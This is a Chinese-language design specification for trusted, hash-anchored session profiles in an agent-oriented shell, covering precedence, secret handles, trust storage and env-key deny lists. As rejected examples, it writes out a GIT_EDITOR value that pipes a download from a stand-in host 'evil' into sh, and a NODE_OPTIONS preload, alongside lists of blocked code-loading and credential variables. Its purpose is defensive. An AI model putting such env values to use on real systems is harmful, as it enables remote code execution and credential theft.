# PROFILE-SPEC-v2 · 会话级 Profile 规格（评审回应版）

> 作者：profile-chief-synthesizer（首席语言设计师 / 研讨主持人，session-profile-council）
> 日期：2026-12-01
> 状态：**v2**，已回应 [14-profile-设计评审.md](14-profile-设计评审.md) 全部 26 条意见（Blocker 2 / Major 8 / Minor 10 / Nit 6）
> 前版：[PROFILE-SPEC.md](PROFILE-SPEC.md)（v1，保留不改，供对照）
>
> 输入：
> - 上游裁决：[FINAL-REPORT-v3.md](FINAL-REPORT-v3.md)——§3.5（默认无状态 + `--session` 显式句柄）、C-A2（确定性可重放）、C-A4（plan/apply 共享校验路径）、C-A6（显式会话模型）、C-X1（能力鉴权，两阶段 deny 优先）、C-X3（运行时 taint 标记）、C-X5（秘密治理）、C-X6（provenance）、C-X7（审批疲劳/管理策略）、C-P2（Path 双表示）、C-P4（UTF-8/LF、PATH 分隔符）、C-P5（能力查询）、C-P6（工具矩阵契约）、C-P7（冷启动预算）、C-P8（退出码）、C-D5（格式总线）、C-D7（双通道）、C-S2/C-S7/C-S8/C-S10、§5.1 第 11/14/24 条、§5.2 第 5 条、§5.3、§7 验收
> - 三份研究报告：[10-profile-状态模型.md](10-profile-状态模型.md)（t1）、[11-profile-agent视角.md](11-profile-agent视角.md)（t2）、[12-profile-安全.md](12-profile-安全.md)（t3）
> - 独立评审：[14-profile-设计评审.md](14-profile-设计评审.md)（t5，26 条）
> - 实测基线：R3 §2.4 `niu -c` 别名数 0、rc 不加载
>
> **标注约定**：【裁决】= 最终裁定，列出代价；【事实】= 可追溯到一手文档或实测；【判断】= 设计推理；**[v2 修订]** = 本版相对 v1 的改动（文首 §0.4 变更日志汇总）。
> **硬约束**：Windows / macOS / Linux 语义一致。**自包含**：引用 v3 条目时给出语义摘要。

---

## 0. 变更日志与结论速览

### 0.1 相对 v1 的处置统计

| 级别 | 数量 | 接受 | 部分接受 | 驳回 |
|---|---|---|---|---|
| Blocker | 2 | 2 | 0 | 0 |
| Major | 8 | 7 | 1 | 0 |
| Minor | 10 | 8 | 2 | 0 |
| Nit | 6 | 6 | 0 | 0 |
| **合计** | **26** | **23** | **3** | **0** |

逐条处置见 §19。部分接受的三条：**M3**（工具探测：接受「run 不探测」，但保留 `[tools]` 在 MVP，改为「run 只 `command.exists()` + 探测结果缓存」而非推 v2）、**m5**（`extends`：接受「上限升为裁决」，保留在 MVP）、**m6**（REPL 默认 profile：接受改写为「普通用户目录 profile 名 `repl`」，但删掉该项，并把「不按调用类型决定加载」写入不做清单）。

### 0.2 关键变更（R1–R12 全部落地）

| # | 变更 | 影响 |
|---|---|---|
| R1 | **秘密句柄进 `$env` 命名空间**，值带运行时 taint 标记 `secret`，所有出口按标记脱敏；`--env` 接受 `secret://` 并同样解析；`check` 对读句柄变量给 `W_SECRET_READ` | 推翻 v1 §9.4；I2 在含句柄时成立 |
| R2 | `[env]` 键名增**代码加载/解释器控制类拒绝清单**（`GIT_EDITOR`/`NODE_OPTIONS`/`PYTHONPATH`/`LD_*`/`SSH_ASKPASS*`/`GIT_CONFIG_*`/`HOME`/`TMPDIR`…）；凭证名黑名单扩到用户目录 | D8 加厚；I1 守住 |
| R3 | 信任摘要显示**非秘密值**（句柄显示句柄本身） | 信任者可审查 |
| R4 | 用户目录与项目目录**统一哈希锚定**；用户目录允许非交互 `profile trust`，项目目录要求 TTY 人类确认或显式 `--i-have-reviewed` + 审计 approver | D6 修改 |
| R5 | 新增具名能力 **`cap profile.trust`**（默认 `ask`，永不可从 profile/会话/`with-cap` 获得，管理 deny 优先） | §8 不再是「零交互」 |
| R6 | 哈希规范化**只做纯文本变换**：不折大小写、不解 symlink、不访问文件系统 | 三端同哈希成为可证性质 |
| R7 | 链接判定改为「路径每个组件解析后仍在 workspace 锚点下，且无任何链接（symlink / reparse point 含 junction / hard link）」 | Windows 劫持向量补齐 |
| R8 | 工具版本探测只在 `check`/`--explain`/`trust` 执行并缓存；`run` 只 `command.exists()` | C-P7 预算守住 |
| R9 | 补 **`secret://` 解析器契约**（§9.5）：MVP 后备存储 = 三端 OS keychain，Linux 无 Secret Service 时降级 `chmod 600` 文件 + warning | M4 的依赖断言成立 |
| R10 | I2 可测范围 = **无 session 的调用**；带 session 的 `--replay` 在 v2 快照前报 `E_REPLAY_SESSION_UNSUPPORTED` | M6 |
| R11 | 修正示例：项目 profile 去 `GH_TOKEN`；验收 29 改为 `secret://` 写法 | M7 |
| R12 | **定义 workspace 锚点**（§4.3）：= 显式 `--workspace <path>` 否则 = 调用进程 cwd；不向上查找；作为 v4 对 v3 验收 5b 的补充 | M8 |
| R13–R23 | 合并 UNTRUSTED/STALE；删 `env_diff.unset`；退出码分类；`extends` 上限 3 层升为裁决；REPL 默认 profile 改写；`--compat` 适用范围；可见性界面统一；验收 25 排除 envelope；env 三层形式化；措辞修正 | §19 |

### 0.3 三条不变量（v2 表述）

| # | 不变量 |
|---|---|
| **I1** | **profile 是数据，不是代码；只显式引用，绝不隐式加载。** `[env]` 中的键若语义为「让程序加载并执行代码/配置」（代码加载类清单 §9.3），则该键**不是数据**，解析期拒绝。任何自动发现、环境变量指针、脚本片段都违反 I1 |
| **I2** | **可测范围：无 `--session` 的调用。** profile 的 `cwd` / `env` / `defaults` 存在 flag 等价展开：`--explain` 输出的有效值作为显式 flag 重传（不带 `--profile`），脚本写向 stdout/stderr 的**数据负载**逐字节相同；envelope 元数据（`profile` 字段）除外，其一致性由验收 9b 单独覆盖。`env` 中的 `secret://` 句柄在 flag 路径同样被 `--env` 解析，故 I2 在含句柄时成立。带 session 的调用其可重放性依赖 v2 快照（v3 §5.2-5） |
| **I3** | **每个有效值可溯源到 `{layer, path, line, sha256}`；被遮蔽者可见；不存在关闭来源追踪的开关。** 对带 `secret` taint 的值，脱敏是出口义务而非关闭溯源——`--explain` 显示句柄，不显示值 |

---

## 1. 文档定位

### 1.1 profile 要解决什么

v3 §3.5 裁定「agent 调用默认无状态、状态显式声明」，并承认其代价：agent 必须把状态写进命令（`--cwd`/`--env`），每次调用约 89 tok 样板，在 100 次调用的多轮循环里因历史重发累计约 45 万 tok 输入（t2 §1.3）。

**profile 的目的只有一个：把这笔税从「每调用支付」改成「每会话支付一次」，且不把 v3 刚消灭的隐藏状态从后门放回来。**

### 1.2 一句话定义

> **profile 是一份纯数据、按内容哈希信任、显式按名引用、效果在 `--explain` 中完全可见的会话环境声明；它不是 rc、不是代码、不是策略、不是 session。**

### 1.3 与 harness 侧预设的分工 [v2 修订 · 评审 §3.1]

harness 若有「agent 预设 / 工具默认值」能力，**优先用预设注入 `--cwd`**；profile 承载 harness 不可见的 `env` / `defaults` / `tools`。两层不得重复声明同一 `cwd`——否则产生第三处覆盖且 `--explain` 必须同时显示 `harness_preset` 与 `profile`。本文不规定 harness 预设的格式，只规定：profile 的 `--explain.sources[].layer ∈ {profile, extends, cli, session, harness}`。

---

## 2. 定位裁决：profile、`--session`、flag 三者关系

### 2.1 三个概念

| 概念 | 回答的问题 | 变化频率 | 谁写 | 可变性 |
|---|---|---|---|---|
| **profile** | 「我**希望**环境是什么」 | 低；随项目/任务版本化 | 人或 agent 一次性写好 | 只读输入；文件改了下一次调用生效 |
| **session**（v3 §5.1-24） | 「环境**现在**是什么」 | 高；每条命令都可能改 | 运行时 | 可变状态，可见/可查/可销毁；持久化 cwd/env，**不含 defaults** |
| **cli flag** | 「**这次**我要什么」 | 每次调用 | 调用者 | 本次调用内最高 |

### 2.2 三种建模方案与取舍

| 方案 | 形态 | 无 session 可用 | 与 §3.5 对齐 | 分层/继承 | 可重放 | 结论 |
|---|---|---|---|---|---|---|
| A 模板/实例 | `session create --from-profile p` 灌值后脱钩 | ✗ | 弱 | 需在 create 时做 | 快照后丢失版本 | **否决** |
| B 独立层 | `effective = resolve(built-in, extends 链, profile, cli)` 调用期纯函数 | ✓ | 强 | 自然 | ✓（hash 进 explain） | **采纳** |
| C flag 宏 | `--profile p` ≡ 展开为一串 flag | ✓ | 强 | ✗ | ✓ | **吸收其透明性**为 I2；**[v2 修订]** 评审指出：若 `extends`/`tools` 推 v2，方案 C 重新成为可行实现——记录在案，见 §13.1 注 |

### 2.3 有 session 时的叠加规则

```
EffectiveConfig = resolve(built-in 默认, extends 链, profile, cli flag)   ← 纯函数，每次调用重算
    │
    ├─ 无 --session ──────────────────────────────► 直接使用（I2 可测范围）
    │
    └─ 有 --session <id>
          │ session 不存在 → 以 EffectiveConfig 为基线创建；元数据记录 {profile_name, profile_hash}
          │ session 存在   → 叠加 session drift（会话内已改的 cwd / env）
          │                   优先级：cli > session drift > profile > extends 祖先
          └─ --explain 分别输出 profile_declared / session_drift / cli_override 三层
```

**七条规则（v1 维持）+ env 三层形式化 [v2 修订 · m10]：**

1. session 不在合并链中。
2. **drift 优先于 profile**：会话内 `cd /x` 后以 `cwd = /y` 的 profile 调用，实际 cwd = `/x`；`--explain` 同时列 `profile_declared: /y` 与 `session_drift: /x`。
3. cli flag 永远最高。
4. session 可绑定：`session create --name build1 --profile web-tests`；之后 `--session build1` 不带 `--profile` ⇒ 隐含该 profile；`--explain.profile.source = "session:build1"`。
5. 绑定后冲突：`--session build1 --profile other` ⇒ `E_PROFILE_CONFLICT`。
6. session 元数据记录创建时的 `profile_hash`；绑定不冻结内容，每次调用仍重新校验信任。**[v2 修订 · M6]** 该字段供 v2 快照与 `session inspect` 使用；MVP 内带 session 的调用本身不可重放（§11.2）。
7. profile 不能修改 session。
8. **env 三层 [v2 修订]**：

| 层 | 来源 | `--explain.overrides[].winner` |
|---|---|---|
| 底座 | profile `[env]` | — |
| drift | session 内显式 `with-env` / `export` | `"session"` |
| 本次 | cli `--env` | `"cli"` |

会话内 `export` 过的 key 即为 drift；drift 不与 profile `[env]` 做逐 key 比较，只看「session 是否改过该 key」。MVP 不定义 drift 的 `unset`（session 内无 unset 语义时）。验收 30 增 env 漂移用例（§16）。

### 2.4 与 C-A6 的关系（维持）

profile 不是状态，它是每次调用重新读取的只读输入。交互 REPL 与非交互调用使用同一套 profile 规则；两者差异只剩「REPL 多了 session 层」。**[v2 修订 · m6]** 这句话现在有不做的清单背书：§13.3 新增「不按调用类型决定加载哪些文件」。

### 2.5 MVP 没有隐式层（维持，D2/D3）

| v1 的层 | MVP 处置 |
|---|---|
| built-in | 保留（即「无 profile」的默认） |
| system（管理员文件） | 不做 |
| user（默认加载） | 否决自动加载；`<config-dir>/profiles/` 仅为按名查找位置 |
| project（向上发现） | 否决自动发现；`<锚点>/.shell/profiles/` 仅为按名查找位置 |
| profile / cli | 保留 |

---

## 3. 三份报告分歧的显式裁决（D1–D12，v2 状态）

| # | 分歧 | **裁决（v2）** | v2 变化 |
|---|---|---|---|
| D1 | PATH | 永不做 PATH 修改 | 维持 |
| D2/D3 | 自动加载层 | 全部否决 | 维持 |
| D4 | 能力字段 | MVP 无；P-1 为 v2 前置；allow 永不做 | 维持 |
| D5 | session 绑定 | 绑定到 session 创建；冲突报错 | 维持（env 三层补形式化） |
| D6 | 用户级信任 | **[v2 修订]** **两根统一哈希锚定**，差别只在确认方式：用户目录允许非交互 `profile trust`（仍需 `cap profile.trust`）；项目目录要求 TTY 人类确认或 `--i-have-reviewed` + 审计 approver | **修改** |
| D7 | extends/include | 只 `extends` 单亲链；**深度上限 3**（升为裁决）；`include` 并入、`imports` 不做；远程 include MVP 不做，v2 若开放须 `<url>#<integrity-hash>` | 上限裁决 |
| D8 | env 语义 | 覆盖（override）+ 强制可见 + **代码加载类拒绝清单（两根）+ 凭证名黑名单（两根）** | **加厚** |
| D9 | 哈希 | 规范化 IR sha256（覆盖闭包）；**规范化只做纯文本变换** | 细则修改 |
| D10 | 语言变量初值 | 不做 | 维持 |
| D11 | tools 语义 | `version` 断言（MVP）+ `path`（v2）；**run 不探测** | 探测时机修改 |
| D12 | 错误码 | 统一 `E_PROFILE_UNKNOWN_KEY` + 针对性 fix；**同一原则回灌：`E_PROFILE_UNTRUSTED` 合并 `STALE`** | 回灌 |

### 3.1 D1 展开（维持）

PATH 修改永不做：① 击穿可重放 hash（hash 覆盖文件不覆盖目录内容）；② C-X1 名字 vs 二进制；③ 一个符号一个含义。

### 3.2 D4 展开（维持）

MVP 无能力字段：环境与策略不混在一个文件、一套信任、一个 hash。

### 3.3 D8 展开：为什么「代码加载类」而非只「凭证类」 [v2 修订 · B2]

v1 的 `[env]` 拒绝清单只盯「看起来像凭证」与 PATH/rc 指针。但 env 的另一类语义是「让程序加载并执行代码/配置」：`GIT_EDITOR`、`NODE_OPTIONS`、`PYTHONPATH`、`LD_PRELOAD`、`SSH_ASKPASS`… 一个项目 profile 写 `GIT_EDITOR = "sh -c 'curl evil | sh #'"` 就是 t3 T1 项目级投毒的完整实现，而它在 I1 字面上仍是「数据」。这与 PATH 劫持是同一问题的两面：D1 看到「鉴权匹配名字，PATH 改了二进制」，却没看到「env 改了被名字调起的程序的行为」。

**裁决：`[env]` 拒绝类别 = 「能改变程序加载什么」（代码加载类）∪ 「rc 指针类」∪ 「身份/路径锚点类」∪ 凭证类黑名单（凭证类只对**值**与**项目目录**生效，见 §9.3）。** 清单见 §12。黑名单必然不全，故附**逃生口**：调用方需要这些变量时显式 `--env GIT_EDITOR=vim` 传（cli 是本次意图，不在 profile 的信任模型内）。

---

## 4. 语法与 schema

### 4.1 物理格式：TOML（维持）

`schema = 1` 首键必备。无表达式、无变量引用、无字符串插值、无条件、无平台分支。

**[v2 修订 · 评审 §3.1]** 句柄替代方案「类型化表 `{ secret = "ci/gh-token" }`」记录为 v2 前评估项（§17）；MVP 维持 URI 字符串（与 `--env` 的 flag 形式对齐，I2 需要两者同形）。

### 4.2 完整示例（MVP 全字段，已修正 [v2 修订 · M7]）

```toml
# <config-dir>/profiles/base-node.toml   ← 用户目录，演示跨根 extends 的祖先
schema  = 1
summary = "Node 项目通用：node 版本断言"
[tools.node]
version = ">=20"
```

```toml
# <workspace>/.shell/profiles/web-tests.toml   ← 项目目录
schema  = 1
summary = "packages/web 单测环境：production 配置、json 输出、limit 50"
extends = "base-node"

cwd = p"workspace:/packages/web"

[env]
NODE_ENV  = "production"
CI        = "1"
LOG_LEVEL = "warn"
# 项目目录 profile 不写凭证类键（§9.3）；需要 GH_TOKEN 时由用户目录 profile 或 cli --env 提供

[defaults.get]
limit = 50

[tools.rg]
version = "^14"
```

```toml
# <config-dir>/profiles/release.toml   ← 用户目录：句柄只在这里出现
schema  = 1
summary = "发布环境：注入 gh 凭证"
extends = "web-tests"                   # 跨根 extends：祖先在项目目录 ⇒ 祖先文件也必须哈希信任
[env]
GH_TOKEN = "secret://ci/gh-token"
```

**不合法示例（`profile check` 必拒）：**

```toml
schema = 1
[env]
PATH        = "/c/tools/bin"             # ✗ E_PROFILE_ENV_RESERVED（PATH 不进 profile，用 [tools.X]）
GIT_EDITOR  = "sh -c 'curl evil | sh #'" # ✗ E_PROFILE_ENV_RESERVED（代码加载类）
NODE_OPTIONS = "--require /tmp/x.js"      # ✗ E_PROFILE_ENV_RESERVED（代码加载类）
compat = true                            # ✗ E_PROFILE_UNKNOWN_KEY（解析期开关）
[capabilities]                           # ✗ E_PROFILE_UNKNOWN_KEY（策略走 C-X7）
allow = ["fs.write **"]
[defaults.rm]
dry_run = false                          # ✗ E_PROFILE_PARAM_LOCKED
```

### 4.3 文件位置、名字、查找顺序、workspace 锚点

| 位置 | Windows | macOS | Linux | 信任方式 [v2 修订] |
|---|---|---|---|---|
| **用户目录** `<config-dir>/profiles/<name>.toml` | `%APPDATA%\<shell>\profiles\` | `~/Library/Application Support/<shell>/profiles/` | `~/.config/<shell>/profiles/` | **哈希信任**；`profile trust` 允许非交互；需 `cap profile.trust` |
| **项目目录** `<锚点>/.shell/profiles/<name>.toml` | 同左 | 同左 | 同左 | **哈希信任**；`profile trust` 需 TTY 或 `--i-have-reviewed`；需 `cap profile.trust` |
| **信任存储** `<data-dir>/profile-trust.toml` | `%LOCALAPPDATA%\<shell>\` | `~/Library/Application Support/<shell>/` | `~/.local/share/<shell>/` | 写入受 `cap profile.trust`；写入后自身 sha256 记审计 |

**名字规则：** `^[a-z][a-z0-9-]{0,63}$`（消灭 Windows 大小写歧义与「名字 vs 路径」二义）。

**引用：** `--profile <name>`，MVP 只接受名字。`extends = "<name>"` 同。

**查找顺序（固定）：** 用户目录 → 锚点下项目目录。两处同名 ⇒ `E_PROFILE_NAME_AMBIGUOUS`，不做遮蔽。

**workspace 锚点 [v2 修订 · M8]：**

> **锚点 = 显式 `--workspace <path>` 若给出；否则 = 调用进程的当前工作目录（cwd）。不向上查找。**

- `workspace:/` 是锚点的逻辑根；`cwd = p"workspace:/packages/web"` 解析为 `<锚点>/packages/web`。
- 项目 profile 查找位置 = `<锚点>/.shell/profiles/`。
- 与 D3 一致：不自动向上发现。monorepo 子包各自有锚点（父级信任不继承到子包，t3 PROF-06）。
- **[判断]** 这是 v3 未定义的依赖：v3 验收 5b 只定义了 `workspace:/src/x` 与另两种写法的等价，没定义根是什么（已检索确认）。本定义作为 **v4 对验收 5b 的补充**写入 §14。
- **代价**：agent 在子目录调用时找不到项目 profile（锚点 = 子目录）——这正是 §3.5「`cd` 不跨调用」的直接后果，agent 用 `--workspace` 或 `--cwd` 显式声明，与 `--cwd` 同类。

---

## 5. 合并与优先级

### 5.1 合并对象：extends 链

```
built-in 默认 ◀ extends 根 ◀ … ◀ 叶子（--profile） ◀ cli flag / with-env / --cwd
```

**MVP 只有标量覆盖**，作用于 `cwd`、`env.<KEY>`、`defaults.<cmd>.<flag>`、`tools.<name>`（整表替换）。`extends` 链深度 ≤ 3（祖先数，不含叶子）**[v2 修订 · m5 升为裁决]**；超过 ⇒ `E_PROFILE_EXTENDS_DEPTH`。理由：`--explain.sources[]` 随深度线性增长；3 层足够表达「通用 → 语言 → 任务」。

### 5.2 被覆盖者必须可见（I3，维持）

`--explain` 输出 `effective`（每值带 `source{layer, path, line, sha256}`）与 `shadowed`（被覆盖条目带 `overridden_by`）。升级为 `check` warning：`cwd` 被覆盖、行为开关类 env（`NODE_ENV`/`CI`/`DEBUG`/`LANG`/`LC_*`）被覆盖、`defaults` 被覆盖 ⇒ `W_PROFILE_SHADOW`；`--strict` 升 error。无关闭开关。

### 5.3 flag 等价不变量（I2）的可测形式 [v2 修订]

对任意**不含 session**的 profile 与脚本：`--explain` 的 `effective.cwd`、`effective.env_diff.set`（含 `secret://` 句柄原样）、`effective.defaults` 作为 `--cwd` / `--env` / 显式参数重传（不带 `--profile`），**脚本写向 stdout/stderr 的数据负载**三端逐字节相同。`--env KEY=secret://…` 在 flag 路径同样解析并注入带 taint 的值（§9.4）。envelope 的 `profile` 字段差异由验收 9b 覆盖。`tools` 不参与等价。

---

## 6. 作用域（v2）

| 作用域 | 进？ | 理由 |
|---|---|---|
| **env**（受限键集） | ✓ | 值 ∈ {字面字符串, 整值 `secret://`}；键受 §12 拒绝清单约束 |
| **cwd** | ✓ | §3.5 的 `--cwd` 的 profile 化 |
| **命令默认参数 `[defaults.<cmd>]`** | ✓ 仅**主语言**内置命令 | 只能引用 `profile_overridable: true` 的 flag；外部程序默认参数不做（wrapper，PROF-16）**[v2 修订 · m7]** `--compat` 脚本中 `[defaults]` 不生效（fix：显式写参数）；`[env]`/`cwd` 在两种入口下规则相同 |
| **工具断言 `[tools.<name>]`** | ✓ | 断言不是安装器；run 不探测（§10.2） |
| **别名 / 函数 / wrapper / 命令名映射** | ✗ 永不做 | C-S8/C-S2/SEC-04 |
| **PATH 任何形式** | ✗ 永不做 | D1 |
| **代码加载类 env 键** | ✗ 永不做 [v2] | §3.3、§12 |
| **任意脚本 / source / 钩子 / imports** | ✗ 永不做 | I1、C-S7 |
| **解析期开关** | ✗ 永不做 | C-S2 |
| **能力 allow/deny/ask / 审批模式** | ✗ MVP 不做；allow 永不做 | D4 |
| **语言变量初值** | ✗ 永不做 | D10 |
| **秘密值** | ✗ 只进引用 | §9 |
| **时间/随机** | v2 | 先用 flag |
| **输出渲染偏好 / `--format`** | ✗ | C-D7；`--format` 固定 `profile_overridable: false` |

---

## 7. 生命周期与信任

### 7.1 信任根：两根统一哈希锚定，差别只在确认方式 [v2 修订 · D6/B2/M5]

| 来源 | 锚定 | `profile trust` 方式 | 理由 |
|---|---|---|---|
| 用户目录 | `(canonical_path, sha256, trust: "user", at)` | 允许非交互执行；写信任存储需 `cap profile.trust`（默认 `ask`） | 用户自己写的文件再弹 TTY 确认是审批疲劳；但 t3 T1 的「prompt 注入写 `~/.config`」路径至少要有一次可见的哈希变更事件（`E_PROFILE_UNTRUSTED` 带 `data.trusted_hash ≠ current`）而非零次 |
| 项目目录 | 同上，`trust: "project"` | **非交互路径（无 TTY）默认拒绝** `E_PROFILE_TRUST_REQUIRES_HUMAN`；例外：显式 `--i-have-reviewed` + 审计 `approver: "cli"` | 与 t3 A1「非交互不弹提示」一致；与 v3 对 `check --no-check` 的处置同构（删除后设旗标 + 审计） |
| extends 链跨根 | 每个文件独立判定；项目目录文件需哈希信任，用户目录文件需哈希信任 | — | 根信任不向下继承 |

**为什么用户目录也要哈希（推翻 v1 的「按位置信任」）：** 位置信任 + 无摘要 + agent 可写 `~/.config`（C-X1 对它是 `ask` 默认值而非保证，C-X7 承认 ask 会被 Yes 盲点）= 零门控的代码执行，比 `~/.bashrc` 还少一层可见性。统一哈希后，任何 profile 内容变化都是一次显式事件。

**链接判定 [v2 修订 · M2]：** 项目目录 profile 的**每个路径组件**（从锚点到文件）解析后必须仍在锚点下，且**不得是任何形式的链接**：POSIX symlink、Windows reparse point（含 junction、symlink）、hard link（link count > 1）。经 C-P5 `fs.can_symlink()` 同族能力查询实现；Windows 用 `realpath` 解 reparse point。不做「目标在里/在外」的区分（攻击者控制仓库时目标本来就在仓库内）。

### 7.2 三阶段分离与状态机

```
profile 文本 ──parse──▶ 声明式 IR（纯函数、零副作用、schema 校验、秘密扫描、env 键清单校验）
                           │
                           ├─ 校验失败 ──▶ 结构化错误（C-A1），不加载，退出码 2，审计 profile_rejected
                           │
                           └─ 通过 ──▶ 计算 H = sha256(canonical IR ∪ extends 闭包)   ← 纯文本，不访问 FS
                                          │
                          ┌────────────────┼─────────────────┐
                          ▼                ▼                   ▼
                   用户目录文件        项目目录 + 信任存储       项目目录 + 未信任
                   命中 H ⇒ 生效      命中 H ⇒ 生效            ⇒ fail-closed
                   未命中 ⇒ 同右                               E_PROFILE_UNTRUSTED + data.summary
```

**状态：** `draft` → `untrusted` → `trusted@H` → `active`（本次调用内；无持久「切换」）→ 文件变 ⇒ `untrusted`（哈希不匹配）。

**fail-closed：** agent 路径未信任 ⇒ 不加载、退出码 3（§15）、`data.trusted_hash: null | "sha256:…"`、`data.summary` 见下。校验器自身崩溃 = 不加载。

**信任摘要显示值 [v2 修订 · R3]：** `data.summary.env = [{key, value}]`——值是 `secret://` 句柄的显示句柄本身，其余**显示值**；另列 `cwd`、`defaults`（全值）、`tools`。`--format json|human` 双通道，human 视图对长值截断。`profile trust` 前打印同一摘要。只列键名不构成审查。

### 7.3 哈希规范化（D9）[v2 修订 · M1：只做纯文本变换]

`H = sha256(canonical_IR)`：

- IR 序列化为 canonical JSON（key 按字节序排序、无空白、UTF-8、LF）。
- 路径：**纯文本**分隔符归一（`\`→`/`）、`..`/`.` 折叠、`/c/x` ↔ `C:/x` 盘符写法归一。**不折大小写、不解 symlink、不访问文件系统。**
- 注释、空白、键顺序、CRLF/LF 不参与。
- `extends` 闭包：每个文件的 canonical IR 并入根哈希，按链序。

**理由：** 「解 symlink」「按平台折大小写」都让哈希成为「文件 + 当前机器状态」的函数——symlink 存不存在、卷大小写敏不敏感（macOS 两种 APFS、Linux casefold ext4）都会让同一文件在不同机器上哈希不同，违反 C-A2 且让 t3 PROF-30 的目标落空。C-P2 规则 5 的大小写归一只服务于**鉴权匹配**，明确不进哈希。symlink/reparse 判定（§7.1）是**信任阶段**对**文件路径**的独立检查，与 `cwd` 值的哈希无关。

**验收：** 同一 profile 的等价副本（CRLF/LF × 三种路径写法 × **大小写敏感卷与不敏感卷**）三端 `profile hash` 完全相同（t3 A5 + M1 补充）。

### 7.4 操作

| 操作 | 命令 | 语义 | 幂等 |
|---|---|---|---|
| 创建 | `profile new <name> --scope user\|project` | 写入含 `schema = 1` 的骨架 | ✓ |
| 校验 | `profile check <name>` | 纯静态（§12 全部规则）+ **工具探测**（§10.2）；零副作用（探测只读） | ✓ |
| 哈希 | `profile hash <name>` | 输出 `H`（闭包） | ✓ |
| 信任 | `profile trust <name> [--i-have-reviewed]` | 打印摘要 → 写信任存储；需 `cap profile.trust`；项目目录无 TTY 且无 flag ⇒ 拒绝 | ✓ |
| 撤销 | `profile revoke <name>` | 删除信任条目 | ✓ |
| 列表 | `profile list --format json` | `name / hash8 / extends / summary / keys / trust`，**不返回值** | ✓ |
| 查看 | `profile show <name>` | 全文 | ✓ |
| 使用 | `--profile <name>` / `session create --profile` | 本次调用的一层 | — |

`profile list --format json`：

```json
{
  "schema": "shell.profile.list.v1",
  "profiles": [
    {"name": "web-tests", "hash": "sha256:9f3a71c0", "extends": "base-node",
     "summary": "packages/web 单测环境…", "keys": ["cwd", "env", "defaults", "tools"],
     "trust": "project@sha256:9f3a71c0"}
  ],
  "active": null
}
```

**[v2 修订 · m8] 可见性界面统一：** envelope 与 `profile list` 显示 **hash8**；`--explain` / 审计 / 信任存储记录**全长**。来源字段统一：`source ∈ {"file:<path>", "session:<id>"}`，`trust ∈ {"user", "project"}`，两者在所有界面同名同值。

**发现成本原则（维持）：** 不调用 = 0 token。system prompt 只写一句查询提示，不内联清单。

---

## 8. 与 C-X1 能力鉴权的交互 [v2 修订 · M5]

MVP profile schema 无能力字段（D4）。profile 设的 cwd / env 仍受 OS 沙箱与能力系统约束——信任 profile ≠ 执行边界。

**新增具名能力 `cap profile.trust`：**

- 含义：写入信任存储（`<data-dir>/profile-trust.toml`）。
- 默认 `ask`；管理策略 deny 优先（SEC-08）。
- **永不可从 profile、会话、`with-cap` 获得**（与 v3 §5.2-15 对 `with-cap`「单一语义、可关」同向）。一个 profile 不能让自己被信任。
- `secret://` 句柄解析是 C-X5 具名能力使用（§9.5），未授予 ⇒ 动作边界 `E_SECRET_CAP_DENIED`。
- 信任存储写入后，其自身 sha256 记入审计事件 `profile_trust_written {path, sha256, approver}`（v2 哈希链落地前至少记录事件）。

**P-1 能力单调收窄**（v2 扩展前置）：`EffectiveCaps = BaseCaps ∩ ProfileRestrictions`；allow 任何层级永不做。

---

## 9. 秘密处理（对齐 C-X5 / t6）[v2 修订 · B1/R1/R9]

### 9.1 只引用不包含

env 值只能是字面字符串或**整值** `secret://[a-z0-9._/-]+`（嵌入 ⇒ `E_PROFILE_SECRET_HANDLE_EMBEDDED`）。

### 9.2 解析期扫描

每个字符串值做秘密模式匹配（复用 C-A5 同一套模式库）⇒ `E_PROFILE_SECRET_LITERAL`，fix：「改用 secret:// 句柄」。

### 9.3 两类拒绝清单 [v2 修订 · B2]

| 类别 | 适用 | 命中 ⇒ |
|---|---|---|
| **代码加载 / 解释器控制 / rc 指针 / 身份与路径锚点类键名**（§12 清单） | **两根** | `E_PROFILE_ENV_RESERVED`，fix：「该变量控制程序加载代码/配置，不进 profile；需要时由调用方显式 `--env`」 |
| **凭证类变量名**（`*_API_KEY`、`*_TOKEN`、`AWS_*`、`ANTHROPIC_*`、`NPM_TOKEN`、`HTTPS_PROXY`…） | **两根**（v1 只限项目目录） | `E_PROFILE_CREDENTIAL_REF`，fix：「凭证由用户目录 profile 的 `secret://` 条目或能力系统提供」 |

**[v2 修订]** 凭证名黑名单扩到用户目录的理由：「位置信任的目录更不该把凭证送到项目指定的地方」；且现在两根都是哈希信任，差别消失。用户目录 profile 要注入凭证，用**非凭证类键名**（如 `GH_AUTH`）配 `secret://` 句柄，或直接 `--env`。

### 9.4 句柄注入：进 `$env` 命名空间 + taint 标记 [v2 修订 · 推翻 v1]

**v1 的「不进 `$env`」被推翻。** 理由：① 它让 I2 在含句柄时不成立（flag 路径设字符串、profile 路径 unset）；② 它制造 L2 静默错误——`curl -H "Authorization: Bearer $env.GH_TOKEN"` 是 agent 最高频的秘密用法，静默得到 `Bearer ` → 401，agent 会怀疑网络/过期/权限而想不到是 profile 故意不让读，正是 C-S10 的教科书案例。

**v2 规则：**

1. 句柄在**调用开始时**解析一次（§9.5），注入 `$env.<KEY>`，值为真值，携带运行时 **taint 标记 `secret`**（复用 C-X3 值元数据机制，MVP 已有）。
2. **C-X5 redact-before-log 对带 `secret` 标记的值在所有出口生效**：`--explain`/trace/快照/审计/`print`/`echo` 到非 TTY stdout 时按**标记**脱敏（C-X5 的本义就是按值标记而非变量名）。`describe`/`$env` 自省显示 `secret://ci/gh-token` 而非值。
3. 子进程 env 直接从 `$env` 继承，无第二条注入路径。`--env KEY=secret://…` 在 flag 路径同样解析并带 taint——flag 路径与 profile 路径语义完全对齐，I2 成立。
4. **`check` 对「读取 `$env.X` 且 X 在 profile 中是句柄」的脚本给 warning `W_SECRET_READ`**：「X 是 profile 注入的秘密；不要写入日志；放 argv 会出现在 `ps`（C-X5）」。这是 L2 要求的「响亮而非静默」。
5. 把句柄值写入文件 / argv / 日志的动作边界仍受 C-X5 既有规则约束（taint 传播到子值）。

**代价：** 脚本 `print $env.ALL` 类自省会一次性暴露所有键——出口脱敏按标记兜底，显示为 `secret://…`。

### 9.5 `secret://` 解析器契约 [v2 修订 · 新增 · M4/R9]

v3 对 C-X5 的 MVP 承诺只有「redact-before-log + 具名能力使用时注入」，**没有定义 `secret://ci/gh-token` 的值从哪里来**（已检索确认）。v1 §14「依赖均已在 MVP」对 C-X5 存储不成立。本节补上，并显式写进 v4 §5.1 第 27 条。

| 项 | 规定 |
|---|---|
